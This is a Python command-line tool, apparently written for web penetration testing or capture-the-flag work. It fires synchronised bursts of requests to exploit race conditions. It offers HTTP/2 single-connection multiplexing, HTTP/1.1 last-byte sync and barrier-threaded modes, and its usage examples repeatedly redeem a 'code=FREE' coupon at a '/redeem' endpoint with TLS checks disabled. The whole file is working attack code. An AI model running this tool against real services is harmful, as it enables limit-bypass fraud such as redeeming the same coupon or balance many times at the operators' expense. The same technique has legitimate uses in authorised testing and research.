#!/usr/bin/env python3
"""Race-condition senders. Three modes, pick by what the target speaks.

    python3 race.py h2    https://target/redeem  -n 30 -d 'code=FREE' -H 'Cookie: s=..'
    python3 race.py sync  http://target:1337/redeem -n 30 -d 'code=FREE' -H 'Cookie: s=..'
    python3 race.py threads http://target:1337/redeem -n 30 -d 'code=FREE'

h2      all requests multiplexed on ONE HTTP/2 connection, written together (closest to single-packet)
sync    HTTP/1.1 last-byte sync: N connections, everything sent except the final byte, then released together
threads N threads behind a Barrier (weakest, works everywhere)

Read the status/length histogram: one odd response = the window exists.
"""
import argparse
import asyncio
import collections
import socket
import ssl
import threading
from urllib.parse import urlsplit


def summarize(results):
    hist = collections.Counter((s, l) for s, l, _ in results)
    for (status, length), n in sorted(hist.items(), key=lambda x: -x[1]):
        print(f"  {n:4d} x  status={status}  len={length}")
    seen = set()
    for s, l, body in results:
        if (s, l) not in seen:
            seen.add((s, l))
            print(f"--- sample status={s} len={l}\n{body[:300]}")


def parse_headers(hs):
    return dict(h.split(":", 1) for h in hs) if hs else {}


# ------------------------------------------------------------------ HTTP/2
async def h2_race(url, n, method, data, headers):
    import httpx
    limits = httpx.Limits(max_connections=1, max_keepalive_connections=1)
    async with httpx.AsyncClient(http2=True, verify=False, limits=limits, timeout=30) as c:
        warm = await c.request("GET", url)                       # open the connection first
        print(f"[*] negotiated {warm.http_version}")
        if warm.http_version != "HTTP/2":
            print("[!] server did not negotiate HTTP/2 - use 'sync' mode instead")
        reqs = [c.request(method, url, content=data, headers=headers) for _ in range(n)]
        rs = await asyncio.gather(*reqs, return_exceptions=True)
    return [(r.status_code, len(r.content), r.text) if not isinstance(r, Exception) else ("ERR", 0, repr(r)) for r in rs]


# ------------------------------------------------------------------ HTTP/1.1 last-byte sync
def build_raw(url, method, data, headers):
    u = urlsplit(url)
    path = (u.path or "/") + ("?" + u.query if u.query else "")
    body = data.encode() if isinstance(data, str) else (data or b"")
    h = {"Host": u.netloc, "Connection": "close", "User-Agent": "Mozilla/5.0"}
    if body:
        h["Content-Type"] = "application/x-www-form-urlencoded"
        h["Content-Length"] = str(len(body))
    h.update({k.strip(): v.strip() for k, v in headers.items()})
    head = f"{method} {path} HTTP/1.1\r\n" + "".join(f"{k}: {v}\r\n" for k, v in h.items()) + "\r\n"
    return head.encode() + body


def connect(url):
    u = urlsplit(url)
    port = u.port or (443 if u.scheme == "https" else 80)
    s = socket.create_connection((u.hostname, port), timeout=15)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    if u.scheme == "https":
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=u.hostname)
    return s


def read_all(s):
    out = b""
    try:
        while True:
            d = s.recv(65536)
            if not d:
                break
            out += d
    except (socket.timeout, OSError):
        pass
    return out


def parse_raw(resp):
    head, _, body = resp.partition(b"\r\n\r\n")
    try:
        status = int(head.split(b" ", 2)[1])
    except (IndexError, ValueError):
        status = "ERR"
    return status, len(body), body.decode(errors="replace")


def sync_race(url, n, method, data, headers):
    raw = build_raw(url, method, data, headers)
    socks = [connect(url) for _ in range(n)]
    for s in socks:
        s.sendall(raw[:-1])                # everything but the last byte
    for s in socks:                        # release: tight loop, one byte each
        s.send(raw[-1:])
    results = [None] * n

    def rd(i):
        results[i] = parse_raw(read_all(socks[i]))
        socks[i].close()
    ts = [threading.Thread(target=rd, args=(i,)) for i in range(n)]
    [t.start() for t in ts]
    [t.join() for t in ts]
    return results


# ------------------------------------------------------------------ threads
def threads_race(url, n, method, data, headers):
    import requests
    requests.packages.urllib3.disable_warnings()
    barrier = threading.Barrier(n)
    results = [None] * n

    def go(i):
        s = requests.Session()
        barrier.wait()
        try:
            r = s.request(method, url, data=data, headers=headers, verify=False, timeout=30)
            results[i] = (r.status_code, len(r.content), r.text)
        except Exception as e:  # noqa: BLE001
            results[i] = ("ERR", 0, repr(e))
    ts = [threading.Thread(target=go, args=(i,)) for i in range(n)]
    [t.start() for t in ts]
    [t.join() for t in ts]
    return results


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["h2", "sync", "threads"])
    ap.add_argument("url")
    ap.add_argument("-n", type=int, default=20)
    ap.add_argument("-X", "--method", default=None)
    ap.add_argument("-d", "--data", default=None)
    ap.add_argument("-H", "--header", action="append")
    a = ap.parse_args()
    method = a.method or ("POST" if a.data else "GET")
    headers = {k.strip(): v.strip() for k, v in parse_headers(a.header).items()}
    if a.data and not any(k.lower() == "content-type" for k in headers):
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    if a.mode == "h2":
        res = asyncio.run(h2_race(a.url, a.n, method, a.data, headers))
    elif a.mode == "sync":
        res = sync_race(a.url, a.n, method, a.data, headers)
    else:
        res = threads_race(a.url, a.n, method, a.data, headers)
    summarize(res)


if __name__ == "__main__":
    main()
